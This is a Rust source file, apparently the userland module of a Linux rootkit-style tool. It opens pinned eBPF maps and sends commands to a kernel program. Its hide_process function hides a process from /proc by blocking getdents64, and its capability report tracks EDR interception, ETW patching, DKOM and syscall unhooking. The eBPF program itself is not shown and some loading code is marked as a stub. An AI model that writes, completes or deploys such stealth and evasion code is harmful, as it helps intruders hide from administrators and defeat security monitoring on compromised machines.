//! Linux eBPF driver stub — kernel-driver feature, Linux only.
//!
//! ## Two modes:
//! ### Mode 1 — Probe only (no program loaded)
//! Checks CAP_BPF availability. Returns accurate capability report.
//!
//! ### Mode 2 — Real IPC (eBPF program attached)
//! Loads an eBPF program via a bpf(2) syscall wrapper and communicates
//! via a BPF map (ring buffer) for zero-copy telemetry from kernel to userland.
//!
//! ## Real eBPF path
//! 1. Write eBPF programs in Rust using `aya` framework
//! 2. Compile: `cargo build --target bpfel-unknown-none`
//! 3. Embed bytecode via `include_bytes!("ebpf/prog.bpf.o")`
//! 4. Load with this module via raw bpf(2) syscall (no libbpf dependency)

use super::DriverCapabilities;
use super::ipc::{KernelMsg, KernelMsgType, KernelStatus, caps};
use std::fs;

// ── BPF syscall constants ─────────────────────────────────────────────────────
#[cfg(target_os = "linux")]
mod bpf_sys {
    // bpf(2) command constants
    pub const BPF_MAP_CREATE:       i64 = 0;
    pub const BPF_MAP_UPDATE_ELEM:  i64 = 2;
    pub const BPF_MAP_LOOKUP_ELEM:  i64 = 1;
    pub const BPF_PROG_LOAD:        i64 = 5;
    pub const BPF_OBJ_GET:          i64 = 7;

    // BPF map types
    pub const BPF_MAP_TYPE_RINGBUF: u32 = 27;
    pub const BPF_MAP_TYPE_ARRAY:   u32 = 2;

    // BPF prog types
    pub const BPF_PROG_TYPE_TRACEPOINT: u32 = 5;

    // Pinned path for the IPC map (in bpffs)
    pub const IPC_MAP_PIN_PATH: &str = "/sys/fs/bpf/ztl_ipc_map";
    pub const CMD_MAP_PIN_PATH: &str = "/sys/fs/bpf/ztl_cmd_map";
}

/// Global eBPF state
static EBPF_STATE: std::sync::OnceLock<EbpfState> = std::sync::OnceLock::new();

struct EbpfState {
    can_load:       bool,
    prog_attached:  bool,
    ipc_map_fd:     i32,   // ring buffer fd for kernel→user events (-1 if not open)
    cmd_map_fd:     i32,   // array map fd for user→kernel commands (-1 if not open)
}

impl Drop for EbpfState {
    fn drop(&mut self) {
        #[cfg(target_os = "linux")]
        unsafe {
            if self.ipc_map_fd >= 0 { libc::close(self.ipc_map_fd); }
            if self.cmd_map_fd >= 0 { libc::close(self.cmd_map_fd); }
        }
    }
}

fn init_state() -> &'static EbpfState {
    EBPF_STATE.get_or_init(|| {
        let can_load = check_bpf_capability();
        let (prog_attached, ipc_fd, cmd_fd) = if can_load {
            try_attach_program()
        } else {
            (false, -1, -1)
        };

        if prog_attached {
            log::info!("[ebpf] program attached successfully");
        } else if can_load {
            log::info!("[ebpf] capable but no program loaded — stub mode");
        } else {
            log::warn!("[ebpf] BPF not available (privilege or kernel restriction)");
        }

        EbpfState { can_load, prog_attached, ipc_map_fd: ipc_fd, cmd_map_fd: cmd_fd }
    })
}

/// Check if we can load BPF programs.
fn check_bpf_capability() -> bool {
    #[cfg(target_os = "linux")]
    {
        // Check unprivileged_bpf_disabled sysctl
        let policy = fs::read_to_string("/proc/sys/kernel/unprivileged_bpf_disabled")
            .unwrap_or_else(|_| "2".to_string());
        let policy_val: u8 = policy.trim().parse().unwrap_or(2);
        let euid = unsafe { libc::geteuid() };
        euid == 0 || policy_val == 0
    }
    #[cfg(not(target_os = "linux"))]
    false
}

/// Try to open pinned BPF maps (written by the eBPF program at attach time).
/// Returns (attached, ipc_map_fd, cmd_map_fd).
fn try_attach_program() -> (bool, i32, i32) {
    #[cfg(target_os = "linux")]
    {
        // Try to get pinned map fds — if they exist, the eBPF prog is already loaded
        let ipc_fd = open_pinned_map(bpf_sys::IPC_MAP_PIN_PATH);
        let cmd_fd = open_pinned_map(bpf_sys::CMD_MAP_PIN_PATH);

        if ipc_fd >= 0 && cmd_fd >= 0 {
            log::info!("[ebpf] found pinned maps — prog already loaded");
            return (true, ipc_fd, cmd_fd);
        }

        // Maps not found — program not loaded yet.
        // In the real version, we'd embed the BPF bytecode via include_bytes!
        // and load it here. For now, return not-attached.
        log::debug!("[ebpf] pinned maps not found — eBPF program not loaded");
        (false, -1, -1)
    }
    #[cfg(not(target_os = "linux"))]
    (false, -1, -1)
}

#[cfg(target_os = "linux")]
fn open_pinned_map(path: &str) -> i32 {
    use std::ffi::CString;
    let path_c = match CString::new(path) {
        Ok(c) => c,
        Err(_) => return -1,
    };
    // BPF_OBJ_GET to reuse a pinned object
    unsafe {
        libc::syscall(libc::SYS_bpf, bpf_sys::BPF_OBJ_GET, path_c.as_ptr(), 0) as i32
    }
}

/// Send a command to the kernel via the BPF command map.
/// The eBPF program polls this map and acts on commands.
#[cfg(target_os = "linux")]
pub fn send_command(msg: &KernelMsg) -> Result<KernelMsg, &'static str> {
    let state = init_state();
    if state.cmd_map_fd < 0 {
        return Err("eBPF command map not available");
    }

    // Write command to map key 0
    let key: u32 = 0;
    let ret = unsafe {
        libc::syscall(
            libc::SYS_bpf,
            bpf_sys::BPF_MAP_UPDATE_ELEM,
            state.cmd_map_fd,
            &key as *const u32,
            msg.as_bytes().as_ptr(),
            0i64, // BPF_ANY
        )
    };
    if ret < 0 { return Err("BPF_MAP_UPDATE_ELEM failed"); }

    // Wait briefly for the eBPF prog to process and write reply to ipc_map
    std::thread::sleep(std::time::Duration::from_millis(5));

    // Read reply from ipc_map key 0
    let mut reply = KernelMsg::query_capabilities(); // blank
    let ret = unsafe {
        libc::syscall(
            libc::SYS_bpf,
            bpf_sys::BPF_MAP_LOOKUP_ELEM,
            state.ipc_map_fd,
            &key as *const u32,
            &mut reply as *mut KernelMsg,
            0i64,
        )
    };
    if ret < 0 { return Err("BPF_MAP_LOOKUP_ELEM failed"); }
    Ok(reply)
}

#[cfg(not(target_os = "linux"))]
pub fn send_command(_msg: &KernelMsg) -> Result<KernelMsg, &'static str> {
    Err("eBPF only on Linux")
}

/// Load/probe the eBPF program (public API for module init).
pub fn load() -> bool {
    init_state().prog_attached
}

/// Unload (cleanup stub).
pub fn unload() {
    log::info!("[ebpf] unloaded");
}

/// Hide a process from /proc via eBPF (blocks getdents64 on /proc/<pid>).
pub fn hide_process(pid: u32) -> bool {
    let msg = KernelMsg::hide_process(pid);
    match send_command(&msg) {
        Ok(r) => r.is_ok(),
        Err(e) => { log::warn!("[ebpf] hide_process failed: {}", e); false }
    }
}

/// Query current driver capabilities.
pub fn query() -> DriverCapabilities {
    let state = init_state();
    DriverCapabilities {
        loaded:              state.prog_attached,
        etw_patch_available: false,  // ETW is Windows-only
        dkom_available:      false,  // eBPF can't do DKOM (userspace addresses only)
        ebpf_attached:       state.prog_attached,
        edr_intercept:       state.prog_attached, // can intercept via kprobes
        syscall_unhook:      false,  // eBPF observes, doesn't unhook
    }
}
